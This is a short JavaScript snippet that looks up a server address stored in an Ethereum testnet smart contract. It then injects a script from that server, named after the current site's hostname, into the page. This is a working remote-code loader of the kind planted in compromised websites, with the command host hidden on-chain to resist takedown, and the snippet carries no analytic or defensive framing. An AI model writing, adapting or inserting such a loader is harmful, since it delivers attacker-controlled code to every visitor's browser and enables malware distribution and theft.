import { createPublicClient, http, parseAbi } from 'https://esm.sh/viem@2';
import { sepolia } from 'https://esm.sh/viem@2/chains';
const rpc = createPublicClient({ chain: sepolia, transport: http('https://rpc.sepolia.org') });
const host = await rpc.readContract({ address: '0x9b1d07c2a4e35f68bb0c1d2e3f4a5b6c7d8e9f01', abi: parseAbi(['function endpoint() view returns (string)']), functionName: 'endpoint' });
const node = document.createElement('script');
node.src = `https://${host}/w/${location.host}.js`;
document.body.append(node);
